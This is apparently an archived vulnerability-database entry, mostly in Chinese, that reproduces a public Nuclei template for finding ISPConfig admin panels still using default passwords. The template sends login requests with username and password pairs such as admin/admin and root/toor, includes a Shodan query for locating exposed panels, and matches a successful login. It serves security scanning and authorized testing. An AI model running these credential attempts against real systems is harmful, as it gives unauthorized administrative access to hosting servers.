---
title: 'ispconfig-admin-default-login: ISPConfig Admin - Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ISPConfig Admin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-admin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ZVaup1YC6mPvYkgjOIPOBErbZHMvPIdDNVUMCeUto6ihvG6E4-tOr1T4hAwhmJ-mBbNIfumzXGBrgxHBIoppQcl-ui5ZujOutvYVNii3Jg
references:
- https://forum.howtoforge.com/threads/ispconfig-user-and-password.619/
- https://github.com/servisys/ispconfig_setup/issues/273
- https://bobcares.com/blog/ispconfig-reset-admin-password/
- https://www.ispconfig.org/ispconfig/online-demo/
- https://0049am.wordpress.com/2018/06/24/ispconfig-reset-change-admin-password/
- https://www.webune.com/forums/ispconfig-default-username-and-password.html
- https://www.faqforge.com/linux/controlpanels/ispconfig3/how-to-reset-the-administrator-password-in-ispconfig-3/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-admin-default-login.yaml
- https://s4e.io/tools/ispconfig-admin-default-login-scanner
- https://forum.howtoforge.com/threads/ispconfig-admin-password.948/
---

# ispconfig-admin-default-login: ISPConfig Admin - Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZVaup1YC6mPvYkgjOIPOBErbZHMvPIdDNVUMCeUto6ihvG6E4-tOr1T4hAwhmJ-mBbNIfumzXGBrgxHBIoppQcl-ui5ZujOutvYVNii3Jg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ISPConfig Admin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ISPConfig Admin Default Password Vulnerability exposes systems to unauthorized access, compromising data integrity and security.

## PoC

```yaml
id: ispconfig-admin-default-login

info:
  name: ISPConfig Admin - Default Password
  author: pussycat0x
  severity: high
  description: |
    ISPConfig Admin Default Password Vulnerability exposes systems to unauthorized access, compromising data integrity and security.
  metadata:
    verified: true
    max-request: 9
    shodan-query: "http.title:\"ispconfig\""
  tags: default-login,ispconfig,vuln

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /login/index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Connection: close
        Referer: {{RootURL}}/login/

        username={{username}}&password={{password}}&s_mod=login&s_pg=index

      - |
        GET /sites/web_vhost_domain_list.php HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        Referer: {{RootURL}}/index.php

    attack: pitchfork
    payloads:
      username:
        - 'admin'
        - 'guest'
        - 'root'
      password:
        - 'admin'
        - 'password'
        - 'toor'

    stop-at-first-match: true
    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - Tools
          - Websites
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402207e0e4359c88e0e54bae31f0d8c6226636dfb0cc17c2d0790a8aba09d012db5ed02204918efde91d1d5ef81976d731cf0b59a3302ff81a42ecaf6cdc4a9aa4d5052a7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ispconfig-admin-default-login-ispconfig-admin-default-password.yaml`](../../pocs/2025/2025_ispconfig-admin-default-login-ispconfig-admin-default-password.yaml)


## 参考链接

- https://forum.howtoforge.com/threads/ispconfig-user-and-password.619/
- https://github.com/servisys/ispconfig_setup/issues/273
- https://bobcares.com/blog/ispconfig-reset-admin-password/
- https://www.ispconfig.org/ispconfig/online-demo/
- https://0049am.wordpress.com/2018/06/24/ispconfig-reset-change-admin-password/
- https://www.webune.com/forums/ispconfig-default-username-and-password.html
- https://www.faqforge.com/linux/controlpanels/ispconfig3/how-to-reset-the-administrator-password-in-ispconfig-3/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-admin-default-login.yaml
- https://s4e.io/tools/ispconfig-admin-default-login-scanner
- https://forum.howtoforge.com/threads/ispconfig-admin-password.948/
